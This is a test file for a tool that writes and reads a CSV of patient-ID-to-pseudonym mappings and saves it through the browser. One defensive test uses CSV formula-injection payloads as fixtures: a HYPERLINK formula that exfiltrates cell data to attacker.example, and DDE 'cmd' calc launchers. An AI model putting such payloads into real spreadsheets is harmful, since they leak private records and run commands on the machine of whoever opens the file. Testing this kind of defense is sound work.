import { afterEach, describe, expect, it, vi } from "vitest";
import {
  downloadMapping,
  formulaLike,
  MappingError,
  parseMapping,
  savesThroughDialog,
  serializeMapping,
} from "./mapping.ts";

function code(run: () => unknown): string {
  try {
    run();
  } catch (error) {
    if (error instanceof MappingError) return `${error.code}@${error.line}`;
    throw error;
  }
  return "no error";
}

describe("mapping file", () => {
  it("round-trips IDs with commas, quotes and spaces", () => {
    const mapping = new Map([
      ["MRN 001", "P-002"],
      ['Rossi, "Mario"', "P-001"],
      [" padded ", "P-003"],
    ]);
    const text = serializeMapping(mapping);
    expect(text.split("\r\n")[0]).toBe("real_id,pseudonym");
    expect(text.split("\r\n")[1]).toBe('"Rossi, ""Mario""",P-001');
    // Cells are trimmed on reading, so a padded ID reads back trimmed.
    expect(parseMapping(text)).toEqual(
      new Map([
        ['Rossi, "Mario"', "P-001"],
        ["MRN 001", "P-002"],
        ["padded", "P-003"],
      ]),
    );
  });

  it("reads a BOM, LF endings, blank lines and a header in any case", () => {
    const text = "﻿Real_ID,Pseudonym\n\nA,P-1\nB,P-2";
    expect(parseMapping(text)).toEqual(
      new Map([
        ["A", "P-1"],
        ["B", "P-2"],
      ]),
    );
  });

  // Internal review L7: a spreadsheet evaluates cells starting with = + - @ (or a tab or carriage
  // return), so a crafted patient ID could leak other rows' real IDs when the site opens the file.
  it("neutralises formula-like cells and reads them back", () => {
    const formulas = [
      '=HYPERLINK("https://attacker.example/?d="&A3&B3,"open")',
      "+cmd|' /C calc'!A0",
      "@SUM(1+1)*cmd|' /C calc'!A0",
      "-2+3",
      "\t=1+1",
      "\r=2+2",
      "'=already quoted",
      "'plain",
    ];
    const mapping = new Map(formulas.map((id, i) => [id, `P-${i}`]));
    mapping.set("MRN-1", "=P-9");
    const text = serializeMapping(mapping);
    const cells = text
      .split("\r\n")
      .slice(1)
      .filter((line) => line !== "")
      .flatMap((line) => line.replace(/^"/, "").split(","));
    for (const cell of cells) {
      expect(cell, cell).not.toMatch(/^[=+\-@\t\r]/);
    }
    expect(text).toContain(`"'=HYPERLINK(""https://attacker.example/?d=""&A3&B3`);
    expect(text).toContain("'+cmd|' /C calc'!A0,P-1");
    expect(text).toContain("'@SUM(1+1)");
    expect(text).toContain("MRN-1,'=P-9");
    // Leading tabs and carriage returns are trimmed on reading, as any padding is.
    expect(parseMapping(text)).toEqual(
      new Map([
        ...formulas.map((id, i) => [id.replace(/^[\t\r]/, ""), `P-${i}`] as const),
        ["MRN-1", "=P-9"],
      ]),
    );
  });

  it("reports whether a mapping holds formula-like cells", () => {
    expect(formulaLike("=1+1")).toBe(true);
    expect(formulaLike(" @x")).toBe(true);
    expect(formulaLike("MRN-1")).toBe(false);
    expect(formulaLike("'=1")).toBe(false);
  });

  it("refuses malformed or contradictory files", () => {
    expect(code(() => parseMapping(""))).toBe("header@1");
    expect(code(() => parseMapping("id,code\nA,P-1"))).toBe("header@1");
    expect(code(() => parseMapping("real_id,pseudonym\nA,P-1,x"))).toBe("columns@2");
    expect(code(() => parseMapping("real_id,pseudonym\nA,"))).toBe("empty@2");
    expect(code(() => parseMapping('real_id,pseudonym\n"A,P-1'))).toBe("quote@2");
    expect(code(() => parseMapping('real_id,pseudonym\nA"x,P-1'))).toBe("quote@2");
    expect(code(() => parseMapping("real_id,pseudonym\nA,P-1\nA,P-2"))).toBe("conflict@3");
    expect(parseMapping("real_id,pseudonym\nA,P-1\nA,P-1").size).toBe(1);
  });
});

describe("saving the mapping file", () => {
  const mapping = new Map([["=MRN-1", "P-1"]]);
  const picker = window as unknown as { showSaveFilePicker?: unknown };

  afterEach(() => {
    delete picker.showSaveFilePicker;
    vi.restoreAllMocks();
  });

  // Unconfirmed item 8 of the internal review: Chromium keeps a download's data: URL, the whole
  // file, in its history database. Where the save dialog exists, no download happens.
  it("writes through the File System Access save dialog where it exists", async () => {
    const written: string[] = [];
    const options: unknown[] = [];
    picker.showSaveFilePicker = vi.fn(async (given: unknown) => {
      options.push(given);
      return {
        createWritable: async () => ({
          write: async (text: string) => {
            written.push(text);
          },
          close: async () => {},
        }),
      };
    });
    const click = vi.spyOn(HTMLAnchorElement.prototype, "click");
    expect(savesThroughDialog()).toBe(true);
    expect(await downloadMapping(mapping, "p-mapping.csv")).toBe(true);
    expect(written).toEqual([serializeMapping(mapping)]);
    expect(options[0]).toMatchObject({ suggestedName: "p-mapping.csv" });
    expect(click).not.toHaveBeenCalled();
  });

  it("does nothing more when the user cancels the dialog", async () => {
    picker.showSaveFilePicker = async () => {
      throw new DOMException("cancelled", "AbortError");
    };
    const click = vi.spyOn(HTMLAnchorElement.prototype, "click");
    expect(await downloadMapping(mapping, "p-mapping.csv")).toBe(false);
    expect(click).not.toHaveBeenCalled();
  });

  it("falls back to a data: URL download elsewhere", async () => {
    const links: HTMLAnchorElement[] = [];
    vi.spyOn(HTMLAnchorElement.prototype, "click").mockImplementation(function (
      this: HTMLAnchorElement,
    ) {
      links.push(this);
    });
    expect(savesThroughDialog()).toBe(false);
    expect(await downloadMapping(mapping, "p-mapping.csv")).toBe(true);
    expect(links[0]?.download).toBe("p-mapping.csv");
    expect(decodeURIComponent(links[0]?.href.split(",").slice(1).join(",") ?? "")).toBe(
      serializeMapping(mapping),
    );
  });
});
